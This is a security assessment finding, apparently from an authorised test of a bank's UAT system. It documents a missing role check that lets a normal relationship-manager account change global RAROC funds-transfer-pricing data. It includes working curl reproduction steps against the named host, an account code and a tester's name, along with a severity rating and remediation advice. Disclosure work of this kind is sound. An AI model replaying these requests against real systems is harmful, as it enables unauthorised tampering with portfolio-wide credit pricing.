# CAND-04 — Vertical Authorization Bypass: Normal RM Modifies Global RAROC FTP Master Pricing

## Summary
A normal (non-admin) RM account `C57709` can modify global RAROC master pricing data via the server action `ActionRAROC_MSTFTPCreateOrUpdate` (endpoint `/RiskBasedPricing/screenservices/RiskBasedPricing/RAROC_Masters/RarocMstftpDetail/ActionRAROC_MSTFTPCreateOrUpdate`). Tested: read FTP row ID=1 (Tenors `1 - 14 days`, `FTPVALUE=5.6`), POSTed update with `FTPVALUE=5.61`, read-back confirmed `5.61` persisted, reverted to `5.6` and read-back confirmed original value. Server returned 200 with `Id=1` on both writes. The RAROC Masters screens (FTP Master, Rates, Hurdle rates, etc.) are only visible in admin navigation (admin account shows "Raroc Masters" dropdown; normal account does not), but the CreateOrUpdate action accepts the full entity record from any authenticated user with no role check.

## Severity
**CVSS 3.1: 7.1 (High)** — `AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N`
- Attack vector: Network (authenticated API)
- Attack complexity: Low
- Privileges required: Low (valid RM session)
- User interaction: None
- Scope: Unchanged
- Confidentiality: None
- Integrity: High (global pricing parameter modification affects all RAROC calculations portfolio-wide)
- Availability: None

Rationale: FTP (Funds Transfer Pricing) rates are core inputs to RAROC economic capital and profitability calculations. A normal RM changing the 1-14 day FTP rate from 5.6% to 5.61% (or any value) alters the cost of funds for every deal across the portfolio, impacting all RMs, credit decisions, and reporting. This is a high-integrity impact. 23 other master entities (Rates, Hurdle rates, PD/LGD, Products, etc.) use the same CreateOrUpdate pattern — systemic missing authz.

## Steps to Reproduce
**Prerequisites:** Valid RM session (account `C57709`), `X-CSRFToken` from `crf` cookie.

```bash
# 1. Read current FTP row 1
curl -k -X POST "https://osuat.rbl.bank.in/RiskBasedPricing/screenservices/RiskBasedPricing/RAROC_Masters/RarocMstftps/ScreenDataSetGetRarocMstftps" \
  -H "Content-Type: application/json; charset=utf-8" \
  -H "Accept: application/json" \
  -H "X-CSRFToken: <TOKEN_FROM_CRF_COOKIE>" \
  -d '{
    "versionInfo": {"moduleVersion": "ShkRI3memo+Q0AnfP6Wpdw", "apiVersion": "CDSl5kvxwqxYSeYFvS97Mw"},
    "viewName": "RAROC_Masters.RarocMstftps",
    "screenData": {"variables": {"SearchKeyword": "", "StartIndex": 0, "MaxRecords": 10, "TableSort": ""}},
    "inputParameters": {},
    "clientVariables": {"LastURL": "", "IUserCode": "C57709", "EMPCODE": "", "Username": "Parth Solanki -Ext", "IUserID": 39848}
  }'

# 2. Update FTPVALUE to 5.61
curl -k -X POST "https://osuat.rbl.bank.in/RiskBasedPricing/screenservices/RiskBasedPricing/RAROC_Masters/RarocMstftpDetail/ActionRAROC_MSTFTPCreateOrUpdate" \
  -H "Content-Type: application/json; charset=utf-8" \
  -H "Accept: application/json" \
  -H "X-CSRFToken: <TOKEN_FROM_CRF_COOKIE>" \
  -d '{
    "versionInfo": {"moduleVersion": "ShkRI3memo+Q0AnfP6Wpdw", "apiVersion": "z3ZCCkSOg9wYZGJ9xRPB3A"},
    "viewName": "RAROC_Masters.RarocMstftpDetail",
    "inputParameters": {
      "Source": {
        "ID": "1", "MINR": "1", "MAXR": "14", "TENORS": "1 - 14 days", "TYPE": "1", "FTPVALUE": "5.61"
      }
    }
  }'

# 3. Read-back to confirm
# (repeat step 1)

# 4. Revert to 5.6
# (repeat step 2 with FTPVALUE: "5.6")
```

**Expected (vulnerable):** HTTP 200 on write; read-back shows `FTPVALUE=5.61` then `5.6` after revert.

**Fixed behavior:** HTTP 403 — server verifies caller has admin/master-data role before accepting CreateOrUpdate.

## Proof of Impact
**Oracle type:** `deterministic_diff` — Before write: list API returned `FTPVALUE="5.6"`. After write: list API returned `FTPVALUE="5.61"`. Revert write: list API returned `"5.6"`. Re-verified with fresh session: same sequence works, final value `"5.6"`. The diff is deterministic and fully reversible.

Read response (truncated):
```json
{
  "data": {
    "List": {
      "List": [{
        "RAROC_MSTFTP": {"ID": "1", "MINR": "1", "MAXR": "14", "TENORS": "1 - 14 days", "TYPE": "1", "FTPVALUE": "5.61"}
      }]
    }
  }
}
```

## Impact
- **Portfolio-wide pricing integrity:** FTP rates feed into RAROC economic capital, EAD, expected loss, and profitability calculations for every deal.
- **Systemic pattern:** 24 master entities use identical `ActionRAROC_*CreateOrUpdate` pattern (Rates, Hurdle rates, PD/LGD, Products, Facility Types, Rating Agencies, Business Segments, Sensitive Sectors, Opex, CCF/NF, Tenor Buckets, Wholesale LGD/PD, Export Credit, External/Internal Ratings, Secured/Unsecured, Currency, FX Master, FCTL). All likely vulnerable to normal RM write.
- **Regulatory risk:** Incorrect FTP rates could lead to mispriced capital, erroneous regulatory reporting, and flawed credit decisions.

## Remediation
1. **Enforce role-based access** on all `RAROC_Masters/*/ActionRAROC_*CreateOrUpdate` endpoints: require admin/master-data role (e.g., `RAROC_Masters_Admin`).
2. **Apply at screen level:** The RAROC_Masters screens should have `checkRole('RAROC_Masters_Admin')` — this will propagate to generated server actions.
3. **Platform review:** Audit all OutSystems apps for master-data screens with `checkRegistered()` only — this is a common misconfiguration.

## References
- Validation record: `targets/rbl-uat/state/validations/CAND-04.json` (verdict CONFIRMED, oracle deterministic_diff)
- Related: 23 other master CreateOrUpdate actions untested but same pattern
- Evidence: `targets/rbl-uat/recon/master_write_test.json` (full write/read/revert sequence)
